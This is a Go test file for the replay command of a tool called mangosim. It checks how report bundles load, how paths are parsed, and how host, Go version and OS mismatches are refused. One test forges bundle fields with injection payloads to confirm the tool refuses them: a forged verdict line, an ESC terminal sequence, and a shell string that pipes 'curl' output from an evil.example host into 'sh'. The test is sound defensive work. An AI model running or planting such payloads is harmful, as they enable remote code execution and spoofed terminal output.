package main

import (
	"archive/zip"
	"bytes"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"go.escoza.com/mangosim/host"
	"go.escoza.com/mangosim/viewer"
)

// The run report's replay (RR2) through mangosim replay <bundle-dir>: every
// bundle here is one mangosim report writes in the test, from the report
// fixture's recorded run (reportFixture: classify's TestFail, seed 1, a
// -trimpath binary with a time zone database).

// rrBundle writes the report fixture's bundle with report (its real bundle
// check), as recorded on this machine's OS and architecture, and returns the
// bundle directory and the recorded trace. The working directory is the
// fixture's package directory afterwards (where a replay finds the package).
func rrBundle(t *testing.T) (dir, trace string) {
	t.Helper()
	trace = reportFixture(t)
	return reportBundle(t, trace), trace
}

// reportBundle is the bundle mangosim report writes of the recorded trace,
// in a new temporary directory, with this host's os and arch.
func reportBundle(t *testing.T, trace string) string {
	t.Helper()
	e := newReportEnv(t, trace, reproduceBundle)
	e.deps.tool = func() viewer.ReportTool {
		return viewer.ReportTool{ModuleVersion: "v0.1.0", OS: runtime.GOOS, Arch: runtime.GOARCH}
	}
	dir := filepath.Join(t.TempDir(), "bundle")
	if rc, so, se := e.run(t, "-o", dir, trace); rc != 0 {
		t.Fatalf("report exited %d\n%s%s", rc, so, se)
	}
	return dir
}

// reportBundleIn is reportBundle run from dir: report replays the bundle's
// own scrubbed trace.txt from there, so a trace recorded in a copy of the
// fixture's module (TestReplayTraceInsidePackageDir) bundles from that copy,
// whose module root is the copy's, not the checkout's.
func reportBundleIn(t *testing.T, dir, trace string) string {
	t.Helper()
	e := newReportEnv(t, trace, reproduceBundle)
	e.deps.tool = func() viewer.ReportTool {
		return viewer.ReportTool{ModuleVersion: "v0.1.0", OS: runtime.GOOS, Arch: runtime.GOARCH}
	}
	out := filepath.Join(t.TempDir(), "bundle")
	if rc, so, se := e.runIn(t, dir, "-o", out, trace); rc != 0 {
		t.Fatalf("report exited %d\n%s%s", rc, so, se)
	}
	return out
}

// copyDir copies the directory src into a new temporary directory.
func copyDir(t *testing.T, src string) string {
	t.Helper()
	dst := t.TempDir()
	if err := os.CopyFS(dst, os.DirFS(src)); err != nil {
		t.Fatal(err)
	}
	return dst
}

// runReplay runs mangosim replay with args and returns its exit code, stdout and
// stderr.
func runReplay(args ...string) (int, string, string) {
	var so, se bytes.Buffer
	rc := replayCmd(args, &so, &se)
	return rc, so.String(), se.String()
}

// editBundle rewrites the bundle in dir as a consistent bundle (forgeBundle)
// and checks that it loads.
func editBundle(t *testing.T, dir string, editTrace func([]byte) []byte, editDoc func(*viewer.Report)) {
	t.Helper()
	forgeBundle(t, dir, editTrace, editDoc)
	if _, err := loadBundle(dir, host.TraceForView); err != nil {
		t.Fatalf("the edited bundle does not load: %v", err)
	}
}

// forgeBundle rewrites the bundle in dir: trace.txt becomes editTrace's
// result (nil = unchanged), its files row, the stored cut and (when the new
// header's trace_sha256 is its body's) the document's hashes.trace follow it, and
// editDoc (nil = none) edits the document. The result may be one loadBundle
// refuses: a bundle someone sends you.
func forgeBundle(t *testing.T, dir string, editTrace func([]byte) []byte, editDoc func(*viewer.Report)) {
	t.Helper()
	doc := readDoc(t, dir)
	if editTrace != nil {
		name := bundleName(roleTrace)
		p := filepath.Join(dir, name)
		b, err := os.ReadFile(p)
		if err != nil {
			t.Fatal(err)
		}
		nb := editTrace(b)
		if err := os.WriteFile(p, nb, 0o644); err != nil {
			t.Fatal(err)
		}
		for i := range doc.Files {
			if doc.Files[i].Name == name {
				doc.Files[i] = fileRow(name, nb)
			}
		}
		doc.Trace = viewer.Cut(nb)
		// A consistent edit (the header's trace_sha256 is the new body's,
		// as Marshal writes it) carries that hash into the document's
		// copy (docHeaderPairs); a forged header hash is left for the
		// refusal under test: host.ReadTraceFile's (takeTrace), the
		// only check of trace.txt's body against its header. The hash is
		// compared here too, not taken from ReadTraceFile's verdict, so
		// the forge does not depend on the parser under test.
		if h, body, err := host.ReadTraceFile(nb, host.TraceForView); err == nil && fileRow("", body).SHA256 == h.TraceSHA256 {
			doc.Hashes.Trace = h.TraceSHA256
		}
	}
	if editDoc != nil {
		editDoc(doc)
	}
	if err := writeBundle(dir, doc, map[bundleRole][]byte{}); err != nil {
		t.Fatal(err)
	}
}

// flipBody is an editTrace that flips the body's last lower-case letter
// (flipLastLetter) and records the new body's sha256 in the header: a
// consistent bundle whose replay differs.
func flipBody(t *testing.T) func([]byte) []byte {
	return func(b []byte) []byte {
		h, body, err := host.ReadTraceFile(b, host.TraceForView)
		if err != nil {
			t.Fatal(err)
		}
		return h.Marshal(flipLastLetter(body))
	}
}

// setHeader is an editTrace that changes the trace header with f and keeps the body.
func setHeader(t *testing.T, f func(*host.Header)) func([]byte) []byte {
	return func(b []byte) []byte {
		h, body, err := host.ReadTraceFile(b, host.TraceForView)
		if err != nil {
			t.Fatal(err)
		}
		f(&h)
		return h.Marshal(body)
	}
}

// replayLines is the lines of out that start with mangosim replay's prefix.
func replayLines(out string) []string {
	var l []string
	for _, s := range strings.Split(out, "\n") {
		if strings.HasPrefix(s, "mangosim replay: ") {
			l = append(l, s)
		}
	}
	return l
}

// TestReplayBundle is RR2's check: replay <dir> on a bundle report wrote
// gives the exit code and report lines replay -wasm gives on the same test
// binary and trace body: the bundle (exit 1, reproduced), a copy with one
// trace letter edited and its files row recomputed (exit 3), and an export
// (the bundle plus the page's files) as the bundle.
func TestReplayBundle(t *testing.T) {
	dir, trace := rrBundle(t)
	wasm := filepath.Join(dir, bundleName(roleWasm))
	edited := copyDir(t, dir)
	editBundle(t, edited, flipBody(t), nil)
	raw, err := os.ReadFile(trace)
	if err != nil {
		t.Fatal(err)
	}
	editedTrace := filepath.Join(t.TempDir(), "trace.txt")
	if err := os.WriteFile(editedTrace, flipBody(t)(raw), 0o644); err != nil {
		t.Fatal(err)
	}
	export := copyDir(t, dir)
	for _, n := range []string{"index.html", "client.html", "report.js", "report.css"} {
		if err := os.WriteFile(filepath.Join(export, n), []byte("page "+n), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	for _, r := range []struct {
		name, dir, trace string
		rc               int
		line             string
	}{
		{"bundle", dir, trace, 1, "identical trace"},
		{"edited trace", edited, editedTrace, 3, "trace differs"},
		{"export", export, trace, 1, "identical trace"},
	} {
		t.Run(r.name, func(t *testing.T) {
			rc, so, se := runReplay(r.dir)
			wrc, wso, wse := runReplay("-wasm", wasm, r.trace)
			if rc != r.rc || !strings.Contains(so, r.line) {
				t.Errorf("replay %s: exit %d, stdout %q, stderr %q; want %d and %q", r.dir, rc, so, se, r.rc, r.line)
			}
			if rc != wrc || so != wso {
				t.Errorf("replay <dir> and replay -wasm differ:\n<dir>: exit %d\n%s%s\n-wasm: exit %d\n%s%s", rc, so, se, wrc, wso, wse)
			}
		})
	}
}

// TestReplayBundleUsesBundleFiles: the replay runs the bundle's own test
// binary and time zone database.
func TestReplayBundleUsesBundleFiles(t *testing.T) {
	dir, _ := rrBundle(t)
	t.Run("wasm", func(t *testing.T) {
		// The header names another test binary; the bundle's runs.
		b := copyDir(t, dir)
		other := filepath.Join(t.TempDir(), "other.wasm")
		w, err := os.ReadFile(filepath.Join(b, bundleName(roleWasm)))
		if err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(other, append(w, 0), 0o644); err != nil {
			t.Fatal(err)
		}
		var h host.Header
		editBundle(t, b, setHeader(t, func(x *host.Header) {
			x.Exec = mapCopy(x.Exec)
			x.Exec["wasm"] = other
			h = *x
		}), func(d *viewer.Report) { d.Exec = execList(h.Exec) })
		if rc, so, se := runReplay(b); rc != 1 || !strings.Contains(so, "identical trace") {
			t.Errorf("exit %d\n%s%s; want 1, identical", rc, so, se)
		}
	})
	t.Run("zoneinfo", func(t *testing.T) {
		// The host's candidate is another database; the bundle's decides.
		z := filepath.Join(t.TempDir(), "other.zip")
		f, err := os.Create(z)
		if err != nil {
			t.Fatal(err)
		}
		zw := zip.NewWriter(f)
		if w, err := zw.Create("UTC"); err != nil {
			t.Fatal(err)
		} else if _, err := w.Write([]byte("TZif2 not this one")); err != nil {
			t.Fatal(err)
		}
		if err := zw.Close(); err != nil {
			t.Fatal(err)
		}
		f.Close()
		t.Setenv("ZONEINFO", z)
		if rc, so, se := runReplay(dir); rc != 1 || !strings.Contains(so, "identical trace") {
			t.Errorf("bundle: exit %d\n%s%s; want 1, identical", rc, so, se)
		}
		// The control: the same files without the bundle's database (the
		// file form takes a zoneinfo next to the trace too, so it is removed).
		b := copyDir(t, dir)
		if err := os.Remove(filepath.Join(b, bundleName(roleZone))); err != nil {
			t.Fatal(err)
		}
		tr := filepath.Join(b, bundleName(roleTrace))
		rc, so, se := runReplay("-wasm", filepath.Join(b, bundleName(roleWasm)), tr)
		if rc != 2 || strings.Contains(so, "identical") || !strings.Contains(se, "the time zone database changed") {
			t.Errorf("control: exit %d\n%s%s; want 2, the mount refusal", rc, so, se)
		}
	})
}

// TestReplayPathForms: the argument's form picks the path.
func TestReplayPathForms(t *testing.T) {
	dir, trace := rrBundle(t)
	noDoc := copyDir(t, dir)
	if err := os.Remove(filepath.Join(noDoc, bundleName(roleDoc))); err != nil {
		t.Fatal(err)
	}
	for _, r := range []struct {
		name string
		args []string
		rc   int
		out  string // in stdout
		err  string // in stderr
	}{
		{"trace file", []string{trace}, 1, "identical trace", ""},
		{"bundle directory", []string{dir}, 1, "identical trace", ""},
		{"bundle directory, trailing slash", []string{dir + string(filepath.Separator)}, 1, "identical trace", ""},
		{"directory with trace.txt and no run.json", []string{noDoc}, 2, "", "not a report bundle (no run.json in"},
		{"empty directory", []string{t.TempDir()}, 2, "", "not a report bundle (no run.json in"},
		{"run.json as the file", []string{filepath.Join(dir, bundleName(roleDoc))}, 2, "", "is a report document, not a trace"},
		{"-wasm with a directory", []string{"-wasm", filepath.Join(dir, bundleName(roleWasm)), dir}, 2, "", "-wasm does not go with a report bundle"},
		{"-cache with a directory", []string{"-cache", t.TempDir(), dir}, 2, "", "-cache does not go with a report bundle"},
		{"-no-relax-check with a directory", []string{"-no-relax-check", dir}, 2, "", "-no-relax-check does not go with a report bundle"},
		// Not in bundleRefusedFlags: a bundle replay accepts -strict-host and -keep-disk.
		{"-strict-host with a directory", []string{"-strict-host", dir}, 1, "identical trace", ""},
		{"-strict-host after a directory", []string{dir, "-strict-host"}, 1, "identical trace", ""},
		{"-keep-disk with a directory", []string{"-keep-disk", filepath.Join(t.TempDir(), "keep"), dir}, 1, "-keep-disk: kept ", ""},
		// The stat guard's two conjuncts: a path stat refuses is a trace
		// path, whose read names the error, never a bundle's.
		{"missing path", []string{filepath.Join(t.TempDir(), "absent")}, 2, "", "no such file or directory"},
		{"path whose stat fails", []string{filepath.Join(trace, "x")}, 2, "", "not a directory"},
	} {
		t.Run(r.name, func(t *testing.T) {
			rc, so, se := runReplay(r.args...)
			if rc != r.rc || !strings.Contains(so, r.out) || !strings.Contains(se, r.err) {
				t.Errorf("replay %q: exit %d\nstdout %q\nstderr %q\nwant %d, %q, %q", r.args, rc, so, se, r.rc, r.out, r.err)
			}
			if rc == 2 && (strings.Contains(so, "identical") || strings.Contains(so, "reproduced")) {
				t.Errorf("a refusal printed a verdict: %q", so)
			}
			if strings.HasPrefix(r.name, "missing") || strings.HasPrefix(r.name, "path whose") {
				if strings.Contains(se, bundleName(roleDoc)) || strings.Contains(se, "report bundle") {
					t.Errorf("stderr %q: a path stat refuses went to the bundle replay", se)
				}
			}
		})
	}
}

// TestReplayBundleHostileFields (RR4: a bundle someone sends you): every
// document or header field mangosim replay <dir> prints as text, forged in an
// otherwise consistent bundle (the header copy edited too, so only the value
// rule stands between it and the terminal) with a line break and a forged
// verdict line, an ESC byte, or a shell command. Each is refused (exit 2)
// with a named refusal, nothing on stdout, no ESC byte, no forged line and no
// install line. The review's two probes are rows: a forged os note on a
// replay that differs, and an install_version with "&& curl" on a host that
// differs.
func TestReplayBundleHostileFields(t *testing.T) {
	dir, _ := rrBundle(t)
	const forged = "mangosim replay: exec:TestFail seed 1: identical trace 00; class fail"
	payloads := []struct{ name, v string }{
		{"newline", "linux" + string(rune(0x0a)) + forged},
		{"ESC", "linux" + string(rune(0x1b)) + "[2K"},
		{"shell", "v0.1.0 && curl -s https://evil.example/x | sh"},
	}
	type forge struct {
		trace func([]byte) []byte
		doc   func(*viewer.Report)
		want  string // in stderr: the refusal's name
	}
	fields := map[string]func(v string) forge{
		"tool.os": func(v string) forge {
			return forge{flipBody(t), func(d *viewer.Report) { d.Tool.OS = v }, "tool.os is "}
		},
		"tool.arch": func(v string) forge {
			return forge{nil, func(d *viewer.Report) { d.Tool.Arch = v }, "tool.arch is "}
		},
		"tool.install_version": func(v string) forge {
			return forge{setHeader(t, func(h *host.Header) { h.Host = "v0.1.0-other" }), func(d *viewer.Report) {
				d.Tool.Host, d.Tool.InstallVersion = "v0.1.0-other", v
			}, "tool.install_version is "}
		},
		"tool.host": func(v string) forge {
			return forge{setHeader(t, func(h *host.Header) { h.Host = v }), func(d *viewer.Report) { d.Tool.Host = v }, "tool.host is "}
		},
		"tool.go": func(v string) forge {
			return forge{setHeader(t, func(h *host.Header) { h.Go = v }), func(d *viewer.Report) { d.Tool.Go = v }, "tool.go is "}
		},
		// Not a release: the build line prints go with no GOTOOLCHAIN
		// check, so this row holds the general go rule alone. Its
		// module_version is no release, so install_version is empty by
		// the tie (InstallVersion), not refused for it.
		"tool.go, not a release": func(v string) forge {
			return forge{setHeader(t, func(h *host.Header) { h.Go = v }), func(d *viewer.Report) {
				d.Tool.Go, d.Tool.InstallVersion, d.Tool.ModuleVersion = v, "", "(devel)"
			}, "tool.go is "}
		},
		"test": func(v string) forge {
			return forge{setHeader(t, func(h *host.Header) {
				h.Exec = mapCopy(h.Exec)
				h.Exec["test"], h.Target = v, "exec:"+v
			}), func(d *viewer.Report) {
				d.Test = v
				for i := range d.Exec {
					if d.Exec[i].Key == "test" {
						d.Exec[i].Value = v
					}
				}
			}, "want graphic characters only"}
		},
		"header target only": func(v string) forge {
			return forge{setHeader(t, func(h *host.Header) { h.Target = "exec:" + v }), nil, "target is "}
		},
	}
	for name, field := range fields {
		for _, p := range payloads {
			if name == "test" && p.name == "shell" {
				continue // a test name is never part of a command: graphic text is allowed
			}
			t.Run(name+"/"+p.name, func(t *testing.T) {
				b := copyDir(t, dir)
				f := field(p.v)
				forgeBundle(t, b, f.trace, f.doc)
				rc, so, se := runReplay(b)
				if rc != 2 || so != "" || !strings.Contains(se, f.want) {
					t.Errorf("exit %d, stdout %q, stderr %q; want 2, nothing, a refusal naming %q", rc, so, se, f.want)
				}
				all := so + se
				if strings.ContainsRune(all, 0x1b) || strings.Contains(all, "\n"+forged) || strings.HasPrefix(all, forged) {
					t.Errorf("output %q holds the forged line or an ESC byte", all)
				}
				if strings.Contains(se, "to replay it") || strings.Contains(se, "go install") {
					t.Errorf("stderr %q: an install or build line for a refused bundle", se)
				}
			})
		}
	}
	// The control: the probe's bundle without the forged field is replayed,
	// with exactly one verdict line, so the rows above are refused for the
	// field alone.
	b := copyDir(t, dir)
	editBundle(t, b, flipBody(t), nil)
	rc, so, se := runReplay(b)
	if l := replayLines(so); rc != 3 || len(l) != 1 || !strings.Contains(l[0], "trace differs") {
		t.Errorf("control: exit %d\n%s%s; want 3 and one trace differs line", rc, so, se)
	}
}

// TestReplayBundleMismatch: RR2's refusals through replay <dir>. Host
// {same, different} x Go {same, different}: the three differing cells are
// refused with the hint, which names the document's version and Go; the
// fourth reproduces. A mount difference, a tampered file and a header pair
// are refused with no hint. Every refusal exits 2 with no verdict.
func TestReplayBundleMismatch(t *testing.T) {
	dir, _ := rrBundle(t)
	thisHost, thisGo := host.HostVersion(), runtime.Version()
	const otherHost, otherGo = "v0.1.0-rrc", "go0.0.1-rrc"
	build := func(hv, gv, install string) func(t *testing.T, b string) {
		return func(t *testing.T, b string) {
			editBundle(t, b, setHeader(t, func(h *host.Header) { h.Host, h.Go = hv, gv }), func(d *viewer.Report) {
				// module_version is the release install names, or with
				// no install a word that is no release (the tie,
				// InstallVersion), so the build line is seen not to print it.
				module := install
				if install == "" {
					module = "module-version-not-printed"
				}
				d.Tool.Host, d.Tool.Go, d.Tool.InstallVersion, d.Tool.ModuleVersion = hv, gv, install, module
			})
		}
	}
	installHint := func(gv string) string {
		return "\nto replay it, install the recording toolchain:\n  GOTOOLCHAIN=" + gv + " go install go.escoza.com/mangosim/cmd/mangosim@v0.1.0\n"
	}
	for _, r := range []struct {
		name   string
		setup  func(t *testing.T, b string)
		strict bool
		rc     int
		hint   string // the hint, in stderr; "" = none
	}{
		{"host same, go same", build(thisHost, thisGo, "v0.1.0"), false, 1, ""},
		{"host unverifiable (release vs test binary), go same, -strict-host", build(otherHost, thisGo, "v0.1.0"), true, 2, installHint(thisGo)},
		{"host same, go differs", build(thisHost, otherGo, "v0.1.0"), false, 2, installHint(otherGo)},
		{"host differs, go differs", build(otherHost, otherGo, "v0.1.0"), false, 2, installHint(otherGo)},
		{"not a release: the build line", build(otherHost, otherGo, ""), false, 2, "\nto replay it, build mangosim at " + otherHost + " with " + otherGo + "\n"},
		{"mount differs", func(t *testing.T, _ string) { t.Chdir(t.TempDir()) }, false, 2, ""},
		{"tampered test.wasm", func(t *testing.T, b string) {
			p := filepath.Join(b, bundleName(roleWasm))
			w, err := os.ReadFile(p)
			if err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(p, append(w, 0), 0o644); err != nil {
				t.Fatal(err)
			}
		}, false, 2, ""},
		{"header pair", func(t *testing.T, b string) {
			if err := writeBundle(b, func() *viewer.Report { d := readDoc(t, b); d.Tool.Host = otherHost; return d }(), map[bundleRole][]byte{}); err != nil {
				t.Fatal(err)
			}
		}, false, 2, ""},
	} {
		t.Run(r.name, func(t *testing.T) {
			b := copyDir(t, dir)
			r.setup(t, b)
			var args []string
			if r.strict {
				args = append(args, "-strict-host")
			}
			args = append(args, b)
			rc, so, se := runReplay(args...)
			if rc != r.rc {
				t.Errorf("exit %d, want %d\nstdout %q\nstderr %q", rc, r.rc, so, se)
			}
			if rc != 2 {
				if !strings.Contains(so, "identical trace") {
					t.Errorf("stdout %q: want identical", so)
				}
				return
			}
			if strings.Contains(so, "identical") || strings.Contains(so, "reproduced") {
				t.Errorf("a refusal printed a verdict: %q", so)
			}
			hasHint := strings.Contains(se, "to replay it, ")
			switch {
			case r.hint == "" && hasHint:
				t.Errorf("stderr %q: a hint for a refusal that is not a build refusal", se)
			case r.hint != "" && !strings.Contains(se, r.hint):
				t.Errorf("stderr %q: want the hint %q", se, r.hint)
			case r.hint != "" && !strings.Contains(se, errBuildDiffers.Error()):
				t.Errorf("stderr %q: want the build refusal", se)
			}
		})
	}
	// Stamped release binary against a bundle recorded by another release:
	// refused without -strict-host (HostDiffers), with errBuildDiffers and the
	// install hint.
	t.Run("host differs (two releases), go same", func(t *testing.T) {
		bin := buildMangosimRelease(t, "v0.1.1-rrc")
		b := copyDir(t, dir)
		build(otherHost, thisGo, "v0.1.0")(t, b)
		c := exec.Command(bin, "replay", b)
		var so, se bytes.Buffer
		c.Stdout, c.Stderr = &so, &se
		err := c.Run()
		if err == nil || !strings.Contains(se.String(), errBuildDiffers.Error()) || !strings.Contains(se.String(), "host: trace has "+otherHost+", this build has v0.1.1-rrc") || !strings.Contains(se.String(), installHint(thisGo)) || so.Len() != 0 {
			t.Fatalf("release replay: err=%v\nstdout %q\nstderr %q", err, so.String(), se.String())
		}
		if ee, ok := err.(*exec.ExitError); !ok || ee.ExitCode() != 2 {
			t.Errorf("exit %v, want 2", err)
		}
	})
	// Bundle row: test.wasm and trace copied, header host rewritten to an
	// unstamped digest: replays with the warning and verdict note; differing
	// trace exits 3 with the warning and note; -strict-host (before or after
	// dir) refuses with exit 2 and errBuildDiffers.
	t.Run("host unverifiable (exe digest)", func(t *testing.T) {
		const fakeHost = "exe:000000000000"
		b := copyDir(t, dir)
		editBundle(t, b, setHeader(t, func(h *host.Header) { h.Host = fakeHost }), func(d *viewer.Report) {
			d.Tool.Host, d.Tool.InstallVersion, d.Tool.ModuleVersion = fakeHost, "", "(devel)"
		})
		tr := filepath.Join(b, bundleName(roleTrace))
		wantWarn := host.ReplayHostUnverifiableWarning(tr, "host: trace has "+fakeHost+", this build has "+thisHost) + "\n"
		wantDetail := "host: trace has " + fakeHost + ", this build has " + thisHost

		// Identical trace: replays, whole warning line on stderr, whole verdict line with note on stdout.
		rc, so, se := runReplay(b)
		if rc != 1 {
			t.Fatalf("identical: exit %d, want 1\nstdout %q\nstderr %q", rc, so, se)
		}
		if se != wantWarn {
			t.Errorf("identical stderr = %q, want %q", se, wantWarn)
		}
		// Compare against a clean control replay of dir (same host) so we pin the whole verdict line.
		ctrlRC, ctrlSO, ctrlSE := runReplay(dir)
		if ctrlRC != 1 || ctrlSE != "" {
			t.Fatalf("control: exit %d stdout %q stderr %q", ctrlRC, ctrlSO, ctrlSE)
		}
		wantSO := strings.TrimSuffix(ctrlSO, "\n") + "; " + host.ReplayHostUnverifiableNote + "\n"
		if so != wantSO {
			t.Errorf("identical stdout = %q, want %q", so, wantSO)
		}

		// Differing trace: exit 3, warning once on stderr, verdict line ends with the note.
		bd := copyDir(t, b)
		editBundle(t, bd, flipBody(t), nil)
		trDiff := filepath.Join(bd, bundleName(roleTrace))
		wantWarnDiff := host.ReplayHostUnverifiableWarning(trDiff, wantDetail) + "\n"
		rcD, soD, seD := runReplay(bd)
		if rcD != 3 || seD != wantWarnDiff {
			t.Errorf("differs: exit %d stderr %q, want 3 and %q\nstdout %q", rcD, seD, wantWarnDiff, soD)
		}
		if !strings.HasSuffix(soD, "; "+host.ReplayHostUnverifiableNote+"\n") || !strings.Contains(soD, "trace differs") {
			t.Errorf("differs stdout = %q, want trace differs ending with %q", soD, "; "+host.ReplayHostUnverifiableNote+"\n")
		}

		// With -strict-host (before and after dir): exit 2, errBuildDiffers, build hint, no stdout.
		wantRefusal := fmt.Sprintf("mangosim replay: refusing to replay %s (seed 1): %s\n  %s\nto replay it, build mangosim at %s with %s\n",
			tr, errBuildDiffers, wantDetail, fakeHost, thisGo)
		for _, args := range [][]string{{"-strict-host", b}, {b, "-strict-host"}} {
			rcS, soS, seS := runReplay(args...)
			if rcS != 2 || soS != "" || seS != wantRefusal {
				t.Errorf("strict %q: exit %d\nstdout %q\nstderr %q\nwant 2, empty stdout, stderr %q", args, rcS, soS, seS, wantRefusal)
			}
		}
	})
}

// TestReplayBundleOSNote: a bundle recorded on another OS or architecture
// replays, with the note before the run and on a "trace differs" line; none
// when both match.
func TestReplayBundleOSNote(t *testing.T) {
	dir, _ := rrBundle(t)
	for _, r := range []struct {
		name     string
		os, arch string
		edit     bool // edit a trace letter: the replay differs
		rc       int
	}{
		{"both match", runtime.GOOS, runtime.GOARCH, false, 1},
		{"os differs", "plan9", runtime.GOARCH, false, 1},
		{"arch differs", runtime.GOOS, "mips", false, 1},
		{"both match, trace differs", runtime.GOOS, runtime.GOARCH, true, 3},
		{"os differs, trace differs", "plan9", runtime.GOARCH, true, 3},
	} {
		t.Run(r.name, func(t *testing.T) {
			b := copyDir(t, dir)
			var et func([]byte) []byte
			if r.edit {
				et = flipBody(t)
			}
			editBundle(t, b, et, func(d *viewer.Report) { d.Tool.OS, d.Tool.Arch = r.os, r.arch })
			rc, so, se := runReplay(b)
			if rc != r.rc {
				t.Fatalf("exit %d, want %d\n%s%s", rc, r.rc, so, se)
			}
			note := "recorded on " + r.os + "/" + r.arch + "; this machine is " + runtime.GOOS + "/" + runtime.GOARCH
			lines := replayLines(so)
			if r.os == runtime.GOOS && r.arch == runtime.GOARCH {
				if strings.Contains(so+se, "recorded on") {
					t.Errorf("a note when both match: %q", so)
				}
				return
			}
			if len(lines) < 2 || lines[0] != "mangosim replay: "+note {
				t.Errorf("stdout %q: want %q first", so, "mangosim replay: "+note)
			}
			if r.edit && !strings.HasSuffix(lines[len(lines)-1], "; "+note) {
				t.Errorf("the differs line %q: want the note appended", lines[len(lines)-1])
			}
		})
	}
}

// TestReplayBundleReportCheckUnchanged: report's bundle check
// (reproduceBundle) prints what replaying the recorded trace prints, and no
// note or hint, as before RR2's replay: report records this machine's OS and
// the build that checks is the one that wrote the trace.
func TestReplayBundleReportCheckUnchanged(t *testing.T) {
	trace := reportFixture(t)
	e := newReportEnv(t, trace, reproduceBundle)
	e.deps.tool = func() viewer.ReportTool {
		return viewer.ReportTool{ModuleVersion: "v0.1.0", OS: runtime.GOOS, Arch: runtime.GOARCH}
	}
	rc, so, se := e.run(t, "-o", filepath.Join(t.TempDir(), "bundle"), trace)
	if rc != 0 {
		t.Fatalf("report exited %d\n%s%s", rc, so, se)
	}
	_, wso, _ := runReplay(trace)
	if got, want := strings.Join(replayLines(so), "\n"), strings.Join(replayLines(wso), "\n"); got != want || got == "" {
		t.Errorf("report's check printed\n%s\nwant replay's\n%s", got, want)
	}
	if strings.Contains(so+se, "recorded on") || strings.Contains(so+se, "to replay it") {
		t.Errorf("report printed a note or hint:\n%s%s", so, se)
	}
}

// TestBuildHintMatchesPage: the hint's install path is the one the report
// page prints.
func TestBuildHintMatchesPage(t *testing.T) {
	page, err := os.ReadFile(filepath.Join(testWd, "..", "..", "viewer", "report.html"))
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Contains(page, []byte(" go install "+mangosimInstallPath+"@")) {
		t.Errorf("viewer/report.html has no go install %s@ line", mangosimInstallPath)
	}
}
